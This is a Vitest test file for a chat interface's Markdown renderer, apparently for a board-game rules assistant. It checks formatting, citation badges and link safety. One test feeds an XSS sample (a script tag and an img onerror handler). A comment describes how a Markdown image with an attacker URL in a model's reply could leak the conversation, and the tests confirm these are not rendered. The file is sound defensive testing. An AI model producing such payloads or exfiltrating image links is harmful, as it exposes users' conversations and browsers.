import { describe, expect, it } from "vitest";
import { screen, within } from "@testing-library/react";
import meta, * as S from "@/components/chat/markdown.stories";
import { renderStory } from "../../helpers/render-story";

describe("Markdown", () => {
  it("resposta real: negrito vira <strong> e não sobram asteriscos", async () => {
    const { container } = await renderStory(S.RespostaReal, meta);
    const strongs = [...container.querySelectorAll("strong")].map((s) => s.textContent);
    expect(strongs).toEqual(["Sim.", "Comprar", "Restrições:", "exatamente uma ação", "não pode jogar uma carta"]);
    expect(container.textContent).not.toContain("**");
  });

  it("lista vira <ul>/<li>", async () => {
    await renderStory(S.RespostaReal, meta);
    const list = screen.getByRole("list");
    expect(within(list).getAllByRole("listitem")).toHaveLength(2);
  });

  it("citações viram selos, inclusive dentro de itens de lista", async () => {
    const { container } = await renderStory(S.RespostaReal, meta);
    expect(screen.getByLabelText("Fonte: 3. Turno, 3.1 Comprar, p. 3")).toHaveTextContent("§3.1 · p. 3");
    expect(screen.getAllByLabelText("Fonte: 3. Turno, p. 3")).toHaveLength(2);
    expect(container.textContent).not.toContain("(Fonte:");
  });

  it("itálico, código, lista numerada, tabela e citação em bloco", async () => {
    const { container } = await renderStory(S.Formatacao, meta);
    expect(container.querySelector("em")?.textContent).toBe("itálico");
    expect(container.querySelector("code")?.textContent).toBe("código");
    expect(container.querySelector("ol")).not.toBeNull();
    expect(screen.getByRole("table")).toBeInTheDocument();
    expect(screen.getAllByRole("row")).toHaveLength(3);
    expect(container.querySelector("blockquote")).not.toBeNull();
    expect(screen.getByLabelText("Fonte: 4. Fim de jogo, p. 4")).toBeInTheDocument();
  });

  it("marcadores de símbolo [moeda] continuam visíveis como texto", async () => {
    const { container } = await renderStory(S.Formatacao, meta);
    expect(container.textContent).toContain("2 [moeda]");
  });

  it("HTML cru não vira elemento (sem <script>, sem <img>)", async () => {
    const { container } = await renderStory(S.NaoEncontrado, meta, {
      text: 'Oi <script>alert(1)</script> <img src=x onerror="alert(2)"> <b>negrito</b>',
    });
    expect(container).toHaveTextContent("Oi"); // the plain text shows up
    expect(container.querySelector("script")).toBeNull();
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("b")).toBeNull();
  });

  it("links abrem em nova aba com rel seguro", async () => {
    await renderStory(S.NaoEncontrado, meta, { text: "Veja [a errata](https://exemplo.com/errata)." });
    const link = screen.getByRole("link", { name: "a errata" });
    expect(link).toHaveAttribute("target", "_blank");
    expect(link).toHaveAttribute("rel", expect.stringContaining("noopener"));
  });

  // Phase 8 (D2): an image in the model's Markdown would make the browser fetch an outside URL,
  // which can leak the conversation (e.g. ![](https://attacker/?q=…)). It must never render.
  it("imagem em Markdown não vira <img> nem busca a URL; o link ao lado mantém rel seguro", async () => {
    const { container } = await renderStory(S.NaoEncontrado, meta, {
      text: "Antes ![x](https://a/b.png) depois. Veja [o site](https://a/c) e [![y](https://a/d.png)](https://a/e).",
    });
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("https://a/b.png");
    expect(container.innerHTML).not.toContain("https://a/d.png");
    expect(container).toHaveTextContent("Antes depois. Veja o site e .");
    const link = screen.getByRole("link", { name: "o site" });
    expect(link).toHaveAttribute("href", "https://a/c");
    expect(link).toHaveAttribute("rel", "noopener noreferrer");
    expect(link).toHaveAttribute("target", "_blank");
  });

  it("texto simples sem citação continua igual", async () => {
    await renderStory(S.NaoEncontrado, meta);
    expect(screen.getByText("Não encontrei isso no manual.")).toBeInTheDocument();
  });
});
